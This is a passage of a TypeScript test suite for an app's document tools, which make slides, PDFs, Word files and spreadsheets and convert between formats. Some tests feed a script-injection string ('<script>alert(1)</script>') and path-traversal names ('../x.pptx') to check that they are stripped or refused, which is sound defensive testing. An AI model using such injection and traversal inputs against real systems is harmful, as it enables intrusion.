    expect(out).toMatch(/Made long\.pptx: 4 slides \(1\. title; 2\. One; 3\. Two; 4\. Three\)/)
  })

  it('refuses paths outside the working folder', async () => {
    const dir = mkdtempSync(join(tmpdir(), 'teamly-doc-'))
    const schema = TOOL_MAP.get('create_presentation')!.schema
    expect(schema.parse({ path: 'a', title: 'a', slides: JSON.stringify([{ title: 'b' }]) }).slides).toEqual([{ title: 'b' }])
    await expect(TOOL_MAP.get('create_presentation')!.run(ctxFor(dir), { path: '../x.pptx', title: 'x', slides: [{ title: 'a' }] })).rejects.toThrow(/outside/)
  })

  it('prints Markdown to a PDF, without scripts', async () => {
    const dir = mkdtempSync(join(tmpdir(), 'teamly-doc-'))
    let seen = ''
    const out = await TOOL_MAP.get('create_pdf')!.run(
      ctxFor(dir, async (html) => {
        seen = html
        return Buffer.from('%PDF-1.7 fake')
      }),
      { path: 'report', title: 'Weekly', markdown: '## Wins\n\n| a | b |\n|---|---|\n| 1 | 2 |\n\n<script>alert(1)</script>' }
    )
    expect(out).toMatch(/Made report\.pdf/)
    expect(readFileSync(join(dir, 'report.pdf')).toString()).toMatch(/^%PDF/)
    expect(seen).toContain('<h1>Weekly</h1>')
    expect(seen).toContain('<table>')
    expect(seen).not.toContain('<script>')
    await expect(TOOL_MAP.get('create_pdf')!.run(ctxFor(dir), { path: 'r.pdf', markdown: 'x' })).rejects.toThrow(/desktop app/)
  })

  it('tells teammates to use the built-in makers and where their folder is', async () => {
    const { core, nim } = setup([{ content: 'ok' }])
    const t = core.createTeammate(engineer())
    await core.sendMessage(t.id, null, 'Make a deck')
    await waitFor(() => core.store.listTasks().some((x) => x.status === 'done'))
    const req = nim.requests[0] as { messages: { role: string; content: string }[]; tools: { function: { name: string } }[] }
    expect(req.tools.map((x) => x.function.name)).toEqual(expect.arrayContaining(['create_presentation', 'create_pdf']))
    expect(req.messages[0].content).toContain(core.filesDir(t.id))
    expect(req.messages[0].content).toMatch(/do not write generator scripts/)
  })
})

describe('word, excel and conversions', () => {
  const ctx = (dir: string) =>
    ({ filesDir: dir, fetch: async () => new Response('', { status: 404 }), renderPdf: async (html: string) => Buffer.from(`%PDF-fake ${html.length}`), useOfficeApps: false }) as unknown as Parameters<NonNullable<ReturnType<typeof TOOL_MAP.get>>['run']>[0]
  const run = (name: string, dir: string, input: Record<string, unknown>) => TOOL_MAP.get(name)!.run(ctx(dir), TOOL_MAP.get(name)!.schema.parse(input))

  it('makes a Word document and reads it back', async () => {
    const dir = mkdtempSync(join(tmpdir(), 'teamly-off-'))
    const out = await run('create_document', dir, {
      path: 'offer',
      title: 'Offer letter',
      markdown: '## Role\n\nYou join as **Engineer**.\n\n1. Start Monday\n2. Bring ID\n\n- nested\n  - deeper\n\n| Item | Amount |\n|---|---:|\n| Salary | 100 |\n\n> Welcome!\n\n[site](https://x.test)'
    })
    expect(out).toMatch(/Made offer\.docx/)
    const text = await run('read_file', dir, { path: 'offer.docx' })
    expect(text).toContain('Offer letter')
    expect(text).toContain('Engineer')
    expect(text).toContain('Salary')
  })

  it('makes an Excel workbook with formulas and formats, and reads it back', async () => {
    const dir = mkdtempSync(join(tmpdir(), 'teamly-off-'))
    const out = await run('create_spreadsheet', dir, {
      path: 'budget.xlsx',
      sheets: JSON.stringify([{ name: 'Q1', rows: [['Item', 'Cost'], ['Rent', 1000], ['Food', '250'], ['Total', '=SUM(B2:B3)']], formats: { B: '#,##0' } }, { name: 'Q1', rows: [['a']] }])
    })
    expect(out).toMatch(/Q1 \(4 rows\), Q1 2 \(1 rows\)/)
    const text = await run('read_file', dir, { path: 'budget.xlsx' })
    expect(text).toContain('| Rent | 1000 |')
    expect(text).toContain('Sheet: Q1 2')
  })

  it('converts between formats without office apps', async () => {
    const dir = mkdtempSync(join(tmpdir(), 'teamly-off-'))
    writeFileSync(join(dir, 'data.csv'), 'name,score\n"Ada, L",9\nGrace,10\n')
    expect(await run('convert_file', dir, { input: 'data.csv', output: 'data.xlsx' })).toMatch(/Converted data\.csv to data\.xlsx using Teamly/)
    await run('convert_file', dir, { input: 'data.xlsx', output: 'back.json' })
    expect(JSON.parse(readFileSync(join(dir, 'back.json'), 'utf8'))).toEqual([{ name: 'Ada, L', score: 9 }, { name: 'Grace', score: 10 }])
    await run('convert_file', dir, { input: 'data.xlsx', output: 'back.csv' })
    expect(readFileSync(join(dir, 'back.csv'), 'utf8')).toContain('"Ada, L",9')

    writeFileSync(join(dir, 'notes.md'), '# Notes\n\n- one\n- two\n\n| a | b |\n|---|---|\n| 1 | 2 |\n')
    expect(await run('convert_file', dir, { input: 'notes.md', output: 'notes.docx' })).toMatch(/layout may differ/)
    expect(await run('read_file', dir, { path: 'notes.docx' })).toContain('two')
    await run('convert_file', dir, { input: 'notes.docx', output: 'notes.pdf' })
    expect(readFileSync(join(dir, 'notes.pdf'), 'utf8')).toMatch(/^%PDF/)
    await run('convert_file', dir, { input: 'notes.docx', output: 'tables.xlsx' })
    expect(await run('read_file', dir, { path: 'tables.xlsx' })).toContain('Table 1')
    await expect(run('convert_file', dir, { input: 'notes.md', output: 'notes.mp3' })).rejects.toThrow(/can't turn \.md into \.mp3/)
    await expect(run('convert_file', dir, { input: '../x.md', output: 'y.pdf' })).rejects.toThrow(/outside/)
  })

  it('attaches files into uploads and lists the work folder', async () => {
    const { core } = setup()
    const t = core.createTeammate(engineer())
    const src = mkdtempSync(join(tmpdir(), 'teamly-src-'))
    writeFileSync(join(src, 'brief.pdf'), 'x')
    expect(await core.attachFiles(t.id, [join(src, 'brief.pdf'), join(src, 'brief.pdf')])).toEqual(['uploads/brief.pdf', 'uploads/brief (2).pdf'])
    const listed = await core.listWorkFiles(t.id)
    expect(listed.map((f) => f.path).sort()).toEqual(['uploads/brief (2).pdf', 'uploads/brief.pdf'])
    await core.deleteWorkFile(t.id, 'uploads/brief.pdf')
    expect((await core.listWorkFiles(t.id)).length).toBe(1)
  })
})

describe('pdf structure', () => {
  it('rebuilds headings, bullets and paragraphs from PDF lines', async () => {
    const { pdfPageMarkdown } = await import('../src/main/convert')
    const L = (text: string, size = 11) => ({ text, size, bold: false })
    const md = pdfPageMarkdown(
      [L('Quarterly Report', 24), L('Born: June 28, 1971, Pretoria'), L('Early Life', 16), L('Musk taught himself programming at age 12 and sold his first video'), L('game for about five hundred dollars.'), L('• Tesla (2004): electric cars and'), L('energy storage'), L('• SpaceX (2002): rockets')],
      11,
      [24, 16]
    )
    expect(md).toContain('# Quarterly Report')
    expect(md).toContain('## Early Life')
    expect(md).toContain('Musk taught himself programming at age 12 and sold his first video game for about five hundred dollars.')
    expect(md).toContain('- Tesla (2004): electric cars and energy storage\n- SpaceX (2002): rockets')
  })
})
